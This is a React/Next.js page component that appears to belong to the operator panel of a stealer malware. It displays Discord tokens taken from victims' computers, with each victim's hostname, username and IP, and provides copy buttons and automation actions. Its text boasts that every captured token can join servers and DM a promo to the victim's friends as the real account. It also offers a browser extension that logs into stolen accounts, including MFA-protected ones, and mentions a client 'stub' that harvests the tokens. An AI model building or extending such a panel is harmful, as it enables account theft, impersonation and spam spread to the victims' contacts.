import { requireAdmin } from "@/lib/auth-helpers";
import { db } from "@/lib/db";
import { operatorId } from "@/lib/operator";
import { Badge } from "@/components/ui/badge";
import { Card } from "@/components/ui/card";
import { Button } from "@/components/ui/button";
import { EmptyState } from "@/components/ui/empty-state";
import { TokenActions } from "@/components/admin/token-actions";
import { DiscordSettings } from "@/components/admin/discord-settings";
import { CopyText } from "@/components/shared/copy-text";
import { Download, KeyRound } from "lucide-react";
import { formatDate, timeAgo } from "@/lib/utils";

export const metadata = { title: "Discord tool" };
export const dynamic = "force-dynamic";

export default async function DiscordToolPage() {
  await requireAdmin();
  const ownerId = await operatorId();

  const configRows = await db.siteConfig.findMany({
    where: { key: { in: ["discordInvites", "discordPromo", "discordAuto", "discordBoostGuild"] } },
  });
  const map = new Map(configRows.map((r) => [r.key, r.value]));

  const tokens = await db.logEntry.findMany({
    where: { ownerId, category: "discord" },
    orderBy: { createdAt: "desc" },
    take: 60,
    include: { session: { select: { hostname: true, user: true, ip: true } } },
  });

  return (
    <div className="mx-auto max-w-[1200px]">
      <div className="mb-4">
        <div className="mb-1.5 flex items-center gap-2 text-[10.5px] font-semibold uppercase tracking-[0.16em] text-faint">
          <KeyRound className="size-3.5 text-emerald" /> Discord tool
        </div>
        <h1 className="text-[28px] font-bold tracking-[-0.03em] sm:text-h1">Token automation</h1>
        <p className="mt-1.5 text-[12.5px] text-muted">
          Every captured token can join your servers and DM the promo to its friends â€” as the real
          account, from its own IP.
        </p>
      </div>

      <DiscordSettings
        invites={map.get("discordInvites") ?? ""}
        promo={map.get("discordPromo") ?? ""}
        auto={map.get("discordAuto") === "true"}
        boost={map.get("discordBoostGuild") ?? ""}
      />

      <Card className="mt-3 p-4">
        <div className="flex flex-wrap items-start gap-3">
          <div className="min-w-0 flex-1">
            <h2 className="text-[12px] font-semibold">Browser-Extension (Token-Login)</h2>
            <p className="mt-1 text-[10.5px] leading-5 text-muted">
              Lädt Tokens direkt aus dem Archiv und loggt dich mit einem Klick ein — Cookie +
              localStorage, auch für MFA-Accounts.
            </p>
            <ol className="mt-2 space-y-0.5 text-[10px] leading-4 text-faint">
              <li>1. ZIP herunterladen und entpacken.</li>
              <li>2. Chrome → <span className="font-mono">chrome://extensions</span> → Entwicklermodus an.</li>
              <li>3. „Entpackte Erweiterung laden“ → den Ordner wählen.</li>
              <li>4. In der Extension Panel-URL + deinen Agent-Token eintragen.</li>
            </ol>
          </div>
          <Button asChild variant="secondary" size="sm">
            <a href="/emerald-token-login.zip" download>
              <Download className="size-3.5" /> Extension
            </a>
          </Button>
        </div>
      </Card>

      <Card className="mt-3 overflow-hidden">
        <div className="flex items-center justify-between border-b border-border px-4 py-2.5">
          <h2 className="text-[11.5px] font-semibold">Captured tokens</h2>
          <Badge variant="outline">{tokens.length}</Badge>
        </div>
        {tokens.length === 0 ? (
          <EmptyState
            icon={KeyRound}
            title="No Discord tokens yet."
            description="Tokens appear as soon as a client runs the stub with the Discord module enabled."
          />
        ) : (
          <div className="overflow-x-auto">
            <table className="table-dense w-full min-w-[820px]">
              <thead>
                <tr>
                  <th>Account</th>
                  <th>Token</th>
                  <th>Source PC</th>
                  <th>Captured</th>
                  <th className="text-right">Automate</th>
                </tr>
              </thead>
              <tbody>
                {tokens.map((row) => {
                  const d = row.data as Record<string, string>;
                  const token = d.token ?? d.value ?? "";
                  return (
                    <tr key={row.id}>
                      <td className="text-[11px] font-medium">{d.username || "unknown"}</td>
                      <td>
                        <div className="flex items-center gap-1">
                          <span className="max-w-[240px] truncate font-mono text-[10px] text-muted">{token}</span>
                          <CopyText value={token} label="Copy token" />
                        </div>
                      </td>
                      <td>
                        <div className="text-[10.5px]">{row.session.hostname}</div>
                        <div className="text-[9px] text-faint">{row.session.user} Â· {row.session.ip}</div>
                      </td>
                      <td className="whitespace-nowrap text-[9.5px] text-faint" title={formatDate(row.createdAt)}>
                        {timeAgo(row.createdAt)}
                      </td>
                      <td><TokenActions token={token} /></td>
                    </tr>
                  );
                })}
              </tbody>
            </table>
          </div>
        )}
      </Card>
    </div>
  );
}
